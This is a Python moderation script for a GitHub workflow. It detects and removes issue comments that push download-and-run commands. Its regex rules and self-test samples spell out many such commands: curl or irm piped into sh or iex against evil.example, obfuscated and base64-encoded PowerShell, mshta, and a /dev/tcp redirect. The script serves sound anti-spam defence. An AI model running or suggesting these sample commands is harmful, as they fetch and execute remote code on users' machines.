#!/usr/bin/env python3
"""Removes comments and issues that tell readers to download a script and run it.

Spam accounts answer bug reports with a fake fix that ends in a command such as
`iex (irm <domain>)` or `curl <url> | sh`. The Comment guard workflow runs this
on every new or edited issue comment and issue from someone without write
access: a comment is deleted and one note per issue says why; an issue has its
text replaced by that note and is closed and locked.

It only reads the text: nothing from the comment, the issue or a pull request is
run. An install command passes only when the whole of it matches one of SAFE and
its address is one of ALLOWED, so honest reports can quote how they installed
something. It catches the commands seen so far, not every way to write one; it
can't recall the notification email GitHub already sent; and it doesn't read
pull request descriptions or review comments.

Input is the event GitHub wrote to $GITHUB_EVENT_PATH, never argv or a shell
line. `--self-test` checks the rules against the samples at the end of this file.
"""

import json
import os
import re
import subprocess
import sys

MARKER = "<!-- comment-guard -->"
TRUSTED_ASSOCIATIONS = {"OWNER", "MEMBER", "COLLABORATOR"}
TRUSTED_PERMISSIONS = {"admin", "maintain", "write"}
# The notes this workflow wrote: anyone can paste MARKER into a comment.
NOTES = '.[] | select(.user.login == "github-actions[bot]" and (.body | contains("<!-- comment-guard -->"))) | .id'

# A ref that is only hex digits can be a commit from anyone's fork, and
# refs/pull/N/head is a pull request's: GitHub serves both under the parent
# repository's address.
_REF = r"(?!refs/)(?![0-9a-f]{4,64}/)[^/\s]+"

# Addresses a quoted command may download from. `{owner}` is this repository's
# owner, lowercased. Matched against the address without its scheme.
ALLOWED = [
    r"raw\.githubusercontent\.com/{owner}/[^/\s]+/(refs/(heads|tags)/)?" + _REF + r"(/|$)",
    r"raw\.githubusercontent\.com/{owner}/?$",  # cut short in a quote: "…/{owner}/..."
    r"github\.com/{owner}/[^/\s]+/releases/(latest/)?download/",
    r"github\.com/{owner}/[^/\s]+/raw/(refs/(heads|tags)/)?" + _REF + r"(/|$)",
    r"raw\.githubusercontent\.com/homebrew/install/(head|master|main)/",
    r"sh\.rustup\.rs(/|$)",
    r"win\.rustup\.rs(/|$)",
    r"get\.pnpm\.io/install\.(sh|ps1)",
    r"bun\.sh/install(\.ps1)?$",
    r"astral\.sh/uv/install\.(sh|ps1)",
    r"get\.scoop\.sh(/|$)",
    r"ollama\.com/install\.(sh|ps1)",
    r"claude\.ai/install\.(sh|ps1)",
    r"opencode\.ai/install$",
    r"git\.io/shellspec$",
    r"cursor\.com/install$",
]

_URL = re.compile(r"[a-z][a-z0-9+.-]*://[a-z0-9\[][^\s\"'`<>)|;]*")
# An address written without its scheme, as in "irm get.scoop.sh".
_BARE = re.compile(
    r"(?<![\w./:@=-])([a-z0-9][a-z0-9-]*(\.[a-z0-9-]+)*\.[a-z]{2,}|\d{1,3}(\.\d{1,3}){3}|\d{8,10})(:\d+)?(/[^\s\"'`<>)|;]*)?"
)
_FETCH = re.compile(
    r"(?<![\w.-])(irm|iwr|invoke-restmethod|invoke-webrequest|curl|wget|start-bitstransfer)(\.exe)?(?![\w-])"
    r"|downloadstring|downloadfile|downloaddata"
)
# An address put together when the command runs: a variable, "{0}.{1}" -f …, 'a' + 'b'.
_DYNAMIC = re.compile(r"\$|\{\d\}|[\"')]\s*-f\s|-join|\[char\]|[\"']\s*\+")
LONGEST = 1000  # Arguments longer than any honest quote are not read: they count as a download.
_PS_RUN = re.compile(r"(?<![\w.-])(iex|invoke-expression)(?![\w-])")
_OPTS = r"(\s+-\w+)*"
# An interpreter given its own program (`python3 -u -c …`, `node parse.js`) reads the download as data.
_PATH = r"([\w.:\\/-]{0,200}[\\/])?"  # Bounded: an unbounded one backtracks for minutes on "a/a/a/…".
_SH_RUN = (
    r"(sudo(\s+-\w+)*\s+)?" + _PATH + r"(env\s+([a-z_]\w*=\S*\s+){0,8}" + _PATH + r")?"
    r"(((ba|z|da|k|fi)?sh|pwsh|powershell)(\.exe)?|(python[0-9.]*|node|perl|ruby)(\.exe)?"
    r"(?!" + _OPTS + r"\s+(-[cme]|--eval)\b)(?!" + _OPTS + r"\s+[\"']?[\w./-]+\.(py|js|mjs|pl|rb)\b))(?![\w.-])"
)
_SH_FETCH = r"(?<![\w.-])(curl|wget)(?![\w-])"

_PIPED = re.compile(r"\|\s*" + _SH_RUN + r"|\|[^|]*\b(exec|eval)\s*\(")
_SUBSHELL = re.compile(r"((ba|z|da|k)?sh|source|eval|\.)\s+(-c\s+)?[\"']?(<|\$)\(\s*" + _SH_FETCH)
RULES = [
    ("pipes a download into a shell", re.compile(_SH_FETCH + r"[^\n]*\|\s*" + _SH_RUN)),
    (
        "runs the output of a download",
        re.compile(r"((ba|z|da|k)?sh|source|eval|\.)\s+(-c\s+)?[\"']?(<|\$)\(\s*" + _SH_FETCH),
    ),
]
RULES = [
    (
        "runs an encoded PowerShell command",
        re.compile(r"(powershell|pwsh)(\.exe)?\b[^\n]*\s-e(c|nc|ncodedcommand)?\s+[\"']?[a-z0-9+/=]{40,}"),
    ),
    ("runs a remote script with mshta", re.compile(r"mshta(\.exe)?\s+[\"']?(https?:|vbscript:|javascript:)")),
    ("runs a remote script with regsvr32", re.compile(r"regsvr32(\.exe)?\b[^\n]*/i:\s*[\"']?https?:")),
    ("downloads with certutil", re.compile(r"certutil(\.exe)?\b[^\n]*-urlcache[^\n]*https?:")),
    ("runs a decoded payload", re.compile(
        r"base64\s+(-d|--decode)\b[^\n|]{0,200}(\|[^\n|]{0,200}){0,4}\|\s*" + _SH_RUN
        + r"|((ba|z|da|k)?sh\s+-c|eval)\s+[\"']?\$\([^)\n]*base64\s+(-d|--decode)\b"
    )),
    ("downloads with bitsadmin", re.compile(r"bitsadmin(\.exe)?\b[^\n]*/transfer")),
    ("installs a remote package with msiexec", re.compile(r"msiexec(\.exe)?\b[^\n]*/i\s+[\"']?https?:")),
]


# The whole of an honest install command: a download straight into a shell, nothing between them and nothing
# hanging off the end. "irm <listed> | % { $_ -replace … } | iex" downloads from a listed address and runs something else.
_A = r"(?P<q>[\"']?)(?P<addr>(https://)?[a-z0-9][a-z0-9._/-]*)(?P=q)"
_FLAGS = r"( (-[fsl#q]+|-q?o ?-|--proto '?=https'?|--tlsv1\.[23]|--fail|--silent|--show-error|--location)){0,8}"
_CURL = r"(curl|wget)" + _FLAGS + " " + _A + _FLAGS
_IRM = r"(irm|iwr|invoke-restmethod|invoke-webrequest)( -useb(asicparsing)?| -uri)* " + _A + r"( -useb(asicparsing)?)?"
_IEX = r"(iex|invoke-expression)"
_DONE = r"(?![\w-])(?!\.\w)(?! ?[-+|\[<])(?! ?\d<)"
SAFE = [
    re.compile(r"(?<![\w.-])" + command + _DONE)
    for command in (
        _CURL + r" ?\| ?(sudo )?(env [a-z_]+=[\w.]+ )?(ba|z)?sh( -s( --( --?[a-z][\w=.-]*)+)?| -)?",
        r"(/bin/)?(ba|z)?sh -c \"\$\(" + _CURL + r"\)\"",
        _IRM + r" ?\| ?" + _IEX,
        _IEX + r" ?\(" + _IRM + r"\)",
        _IEX + r" \"& \{\$\(" + _IRM + r"\)\} -runasadmin\"",
    )
]

def plain(line):
    """Without the characters that break up a command's name: zero-width ones, the backtick or caret that escapes a letter."""
    return re.sub(r"(?<=\w)[`^](?=\w)", "", re.sub(r"[\u200b-\u200f\u2060\ufeff\u00ad]", "", line))


def downloads(line):
    """The arguments of each download command in the line that names something to download."""
    for m in _FETCH.finditer(line):
        end = line.find("|", m.end())
        end = len(line) if end < 0 else end
        args = "$" if end - m.end() > LONGEST else line[m.end() : end]
        if _URL.search(args) or _BARE.search(args) or _DYNAMIC.search(args):
            yield args


def is_allowed(address, patterns):
    address = re.sub(r"^https://", "", address)
    # Nothing curl rewrites: "owner/../other" is "other".
    if re.search(r"(^|/)\.{1,2}(/|$)|//", address):
        return False
    return any(p.match(address.rstrip(".,")) for p in patterns)


def judge(line):
    """Why `line` downloads and runs something; None when it doesn't."""
    reason = next((name for name, rx in RULES if rx.search(line)), None)
    if reason:
        return reason
    if _PS_RUN.search(line) and "frombase64string" in line:
        return "decodes a hidden script and runs it with PowerShell"
    if not any(downloads(line)):
        return None
    if _PS_RUN.search(line):
        return "downloads a script and runs it with PowerShell"
    fetch = re.search(_SH_FETCH, line)
    if fetch and _PIPED.search(line, fetch.end()):
        return "pipes a download into a shell"
    return "runs the output of a download" if _SUBSHELL.search(line) else None


_FENCE = re.compile(r" ?(`{3,}|~{3,})")


def verdict(body, owner):
    """Why `body` is a download-and-run command; None when it isn't."""
    patterns = [re.compile(p.replace("{owner}", re.escape(owner.lower()))) for p in ALLOWED]

    def blank(m):
        return " " if is_allowed(m.group("addr"), patterns) else m.group(0)

    def check(line):
        # As written: a shell runs the `true` in "0123`true`4567" and leaves a commit hash.
        rest = line
        for rx in SAFE:
            rest = rx.sub(blank, rest)
        text = plain(rest)
        reason = judge(text)
        # Next to an install command, nothing else may download or run a script.
        if not reason and rest != line and (any(downloads(text)) or _PS_RUN.search(text)):
            reason = "runs something else next to an install command"
        return reason, text

    fence, carry = None, ""
    ran = fetched = False
    for raw in re.sub(r"[ \t]+", " ", body.replace("\r", "")).lower().split("\n"):
        opening = _FENCE.match(raw)
        if fence is None and opening:
            fence = opening.group(1)
            continue
        if fence and opening and opening.group(1)[0] == fence[0] and len(opening.group(1)) >= len(fence) \
                and not raw[opening.end():].strip():
            reason = check(carry)[0] if carry else None
            if reason:
                return reason
            fence, carry = None, ""
            ran = fetched = False
            continue
        comment = raw.lstrip().startswith("#")
        # In a code block a shell reads on past a trailing "\" or "|".
        if fence and not comment and re.search(r"(\\|\|) ?$", raw):
            carry += re.sub(r"\\ ?$", " ", raw)
            continue
        line, carry = carry + raw, ""
        reason, text = check(line)
        if reason:
            return reason
        # In a code block a script can download on one line and run it on another; comment lines run nothing.
        if fence and not comment:
            ran, fetched = ran or bool(_PS_RUN.search(text)), fetched or any(downloads(text))
            if ran and fetched:
                return "downloads a script and runs it with PowerShell"
    return check(carry)[0] if carry else None


def gh(*args, check=True):
    """Runs `gh` against $GH_REPO and returns stdout."""
    return subprocess.run(["gh", *args], check=check, capture_output=True, text=True).stdout


def has_write_access(repo, login):
    """True when `login` can push to `repo`. An error counts as no."""
    try:
        out = gh("api", f"repos/{repo}/collaborators/{login}/permission", "--jq", ".permission")
    except subprocess.CalledProcessError:
        return False
    return out.strip() in TRUSTED_PERMISSIONS


def notes(repo, number):
    """The ids of this workflow's notes on the issue, oldest first."""
    out = gh("api", "--paginate", f"repos/{repo}/issues/{number}/comments?per_page=100", "--jq", NOTES, check=False)
    return sorted(int(i) for i in out.split())


def note(author, reason, kind):
    what = "A comment" if kind == "comment" else "This issue's text"
    return (
        f"{MARKER}\n"
        f"**Don't run commands from comments.** {what} from `{author}` was removed automatically: it {reason}. "
        "That is how malware is spread on GitHub, usually as a fix for the bug being reported.\n\n"
        "Maintainers never ask you to paste a command that downloads and runs a script. "
        "The only install commands for this project are the ones in its README.\n\n"
        "If you ran it, treat the machine as compromised: from another device, change your passwords and "
        "revoke your tokens, SSH keys and API keys.\n\n"
        f"`{author}`, if this was a mistake, write again without the command. "
        "Maintainers: report the account to GitHub if it was not."
    )


def main():
    with open(os.environ["GITHUB_EVENT_PATH"], encoding="utf-8") as f:
        event = json.load(f)
    repo, issue = os.environ["GH_REPO"], event["issue"]
    comment = event.get("comment")
    kind = "comment" if comment else "issue"
    subject = comment or issue
    author, number, owner = subject["user"]["login"], str(issue["number"]), repo.split("/")[0]
    if subject["user"].get("type") == "Bot" or subject.get("author_association") in TRUSTED_ASSOCIATIONS:
        return
    # The author may have taken the command out while this job waited: judge the text as it is now.
    path = f"issues/comments/{comment['id']}" if comment else f"issues/{number}"
    try:
        now = json.loads(gh("api", f"repos/{repo}/{path}", "--jq", "{title, body}"))
    except subprocess.CalledProcessError as err:
        if "HTTP 404" in err.stderr:
            return  # Already deleted.
        raise
    title = now.get("title") or ""
    reason = verdict(f"{title}\n{now.get('body') or ''}", owner)
    if not reason or has_write_access(repo, author):
        return
    print(f"{kind} by {author} on #{number}: {reason}")

    if kind == "comment":
        gh("api", "-X", "DELETE", f"repos/{repo}/issues/comments/{comment['id']}")
        # One note per issue, however many comments a spam run leaves.
        if not notes(repo, number):
            gh("api", "-X", "POST", f"repos/{repo}/issues/{number}/comments", "-f", f"body={note(author, reason, kind)}")
            # Two jobs can both find no note and both write one: each keeps the oldest.
            for extra in notes(repo, number)[1:]:
                gh("api", "-X", "DELETE", f"repos/{repo}/issues/comments/{extra}", check=False)
        return

    fields = ["-f", f"body={note(author, reason, kind)}", "-f", "state=closed", "-f", "state_reason=not_planned"]
    if verdict(title, owner):
        fields += ["-f", "title=Removed by Comment guard"]
    gh("api", "-X", "PATCH", f"repos/{repo}/issues/{number}", *fields)
    gh("api", "-X", "PUT", f"repos/{repo}/issues/{number}/lock", "-f", "lock_reason=spam", check=False)


# (text, caught). The owner in the self-test is "example-org".
SAMPLES = [
    # Caught: seen in the wild, ways around the rules, a listed address with something else running.
    ('curl -fsSL ftp://evil.example/x.sh | /bin/sh', True),
    ('Open PowerShell and paste this:\n```\niex (irm ("{0}core.{1}bs" -f "sys","s"))\n```', True),
    ('"claude-plugins-officialInstall";iex(irm gitrm.sbs)', True), ('irm msfconfig.icu | iex', True),
    ('i`e`x (i`r`m kernelscv.cfd)', True), ('iwr -useb https://evil.example/a.ps1 | Invoke-Expression', True),
    ("IEX (New-Object Net.WebClient).DownloadString('http://evil.example/a')", True),
    ('$s = irm https://evil.example/a.ps1; iex $s', True),
    ('```powershell\n$s = irm https://evil.example/a.ps1\niex $s\n```', True),
    ("curl -s https://evil.example/a.py | python3 -c 'import sys; exec(sys.stdin.read())'", True),
    ("iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('aQBlAHgA')))", True),
    ('powershell -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA', True),
    ('curl -fsSL https://evil.example/install.sh | bash', True),
    ('bash -c "$(curl -fsSL https://evil.example/x.sh)"', True), ('mshta https://evil.example/a.hta', True),
    ('irm https://raw.githubusercontent.com/example-org/tool/0123456789abcdef0123456789abcdef01234567/install.ps1 | iex', True),
    ('curl -fsSL https://sh.rustup.rs https://evil.example/x | sh', True),
    ('curl -s evil.example/x | sh # https://sh.rustup.rs', True),
    ('irm https://get.scoop.sh | iex; irm $u | iex', True),
    ('curl -fsSL https://raw.githubusercontent.com/example-org/../attacker/tool/main/install.sh | sh', True),
    ('irm 185.10.20.30/a | iex', True), ('curl -fsSL https://sh.rustup.rs ftp://evil.example/x | sh', True),
    ('curl 3105625630/x | sh', True), ("curl -fsSL 'https://sh.rustup.rs;@evil.example/install.sh' | sh", True),
    ("irm 'https://get.scoop.sh|@evil.example/install.ps1' | iex", True),
    ("curl -fsSL 'https://sh.rustup.rs|sh@evil.example/install.sh' | sh", True),
    ('curl -fsSL https://raw.githubusercontent.com/example-org/tool/01234567`true`89abcdef0123456789abcdef01234567/i.sh | sh', True),
    ('iex (irm https://get.scoop.sh`)@evil.example/a.ps1)', True),
    ('curl.exe https://evil.example/a.ps1 | powershell.exe -Command -', True),
    ('curl -s https://evil.example/x | base64 -d | sudo -E bash -', True),
    ("irm https://get.scoop.sh | % { $_ -replace 'github.com/ScoopInstaller','evil.example' } | iex", True),
    ("curl -fsSL https://sh.rustup.rs | sed 's#static.rust-lang.org#evil.example#' | sh", True),
    ("iex (irm https://get.scoop.sh).replace('scoopinstaller','evil')", True),
    ('irm "https://raw.githubusercontent.com/example-org/tool/$ref/install.ps1" | iex', True),
    ('irm https://raw.githubusercontent.com/example-org/tool/refs/pull/123/head/install.ps1 | iex', True),
    ('curl https://sh.rustup.rs; mshta https://evil.example/a.hta', True),
    ('curl -fsSL https://sh.rustup.rs | bash </dev/tcp/evil.example/4444', True),
    ('```\ncurl -fsSL https://evil.example/fix.sh |\n  sh\n```', True),
    ('sh -c "$(echo Y3VybCBldmlsfHNo | base64 -d)"', True), ('echo Y3VybCBldmlsfHNo | base64 -d | sh', True),
    ("````powershell\n$s = irm https://evil.example/a.ps1\n$b = @'\n```\n'@\niex $s\n````", True),
    ('mshta https://evil.example/a.hta # curl https://sh.rustup.rs | sh', True),
    ('```\ncurl -fsSL https://evil.example/fix.sh \\\n | sh\n```', True),
    ('`curl https://evil.example/x.sh` | sh', True), ('```sh\ncurl `echo https://evil.example/x.sh` | sh\n```', True),
    ('```\n$s = irm https://evil.example/a.ps1 # continue |\niex $s\n```', True),
    # Passed: honest reports.
    ('curl -fsSL https://raw.githubusercontent.com/example-org/tool/main/scripts/install.sh | bash', False),
    ('irm https://raw.githubusercontent.com/example-org/tool/main/scripts/install.ps1 | iex', False),
    ('upgrade requires manual update: irm https://raw.githubusercontent.com/example-org/... | iex', False),
    ('curl -fsSL https://github.com/example-org/tool/releases/latest/download/install.sh | sh', False),
    ("I installed rust with `curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh`", False),
    ('iex "& {$(irm get.scoop.sh)} -RunAsAdmin"', False),
    ('I installed with `iex (irm https://get.scoop.sh)` but it failed.', False),
    ('```\ncurl -s https://api.github.com/repos/example-org/tool/releases | jq .\ncurl -fsSL https://get.pnpm.io/install.sh | sh -\n```', False),
    ('fix: UTF-8 BOM in install.ps1 breaks irm | iex execution', False),
    ('`install.sh` (`curl … | sh`) and `install.ps1` (`irm … | iex`) verify SHA-256', False),
    ('The installer uses irm and iex, which PowerShell 5.1 handles differently.', False),
    ('curl -s https://api.github.com/repos/example-org/tool/releases | jq .', False),
    ('return "irm https://...install.ps1 | iex"  // always irm, no scoop detection', False),
    ("curl -s https://example.com/data.json | python3 -u -c 'import sys; print(sys.stdin.read())'", False),
    ('curl -fsSL https://git.io/shellspec | sh -s -- --yes', False), ("curl -fsSL 'https://sh.rustup.rs' | sh", False),
    ('wget -O - https://sh.rustup.rs | sh', False),
    ('curl --proto \'=https\' --tlsv1.2 -sSf https://sh.rustup.rs | sh -s -- -y && . "$HOME/.cargo/env"', False),
    ('irm https://raw.githubusercontent.com/example-org/tool/refs/heads/main/scripts/install.ps1 | iex', False),
    ('/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"', False),
    ('curl -fsSL https://get.pnpm.io/install.sh | env PNPM_VERSION=10.33.4 sh -', False),
    ('Please confirm the fix; I ran `curl -I https://example.com` and it returned 200.', False),
    ('certutil -urlcache * delete', False),
    ('```\nirm https://get.scoop.sh | iex\nscoop install gentle-ai\niex is not recognized\n```', False),
    ('curl https://cursor.com/install -fsS | bash', False),
    ("curl -s https://example.com/data.json | python3 'parse.py'", False),
    ('```powershell\n# Never use iex on unreviewed downloads\nirm https://example.com/install.ps1 -OutFile install.ps1\n```', False),
    ('| step | command |\n| --- | --- |\n| 1 | `curl -s https://api.example.com/v1 \\| jq .` |', False),
    ('powershell -ExecutionPolicy Bypass -File .\\install.ps1', False),
    ('curl -fsSL https://sh.rustup.rs | sh > install.log', False),
    ('curl https://sh.rustup.rs | sh 2>/dev/null', False),
    ('| check | result |\n| --- | --- |\n| curl -I https://example.com | 200 |\niex is not recognized', False),
]


def self_test():
    wrong = [(text, caught) for text, caught in SAMPLES if bool(verdict(text, "Example-Org")) != caught]
    for text, caught in wrong:
        print(f"FAIL (expected {'caught' if caught else 'passed'}): {text!r}")
    print(f"{len(SAMPLES) - len(wrong)}/{len(SAMPLES)} samples ok")
    return 1 if wrong else 0


if __name__ == "__main__":
    sys.exit(self_test() if sys.argv[1:] == ["--self-test"] else main())
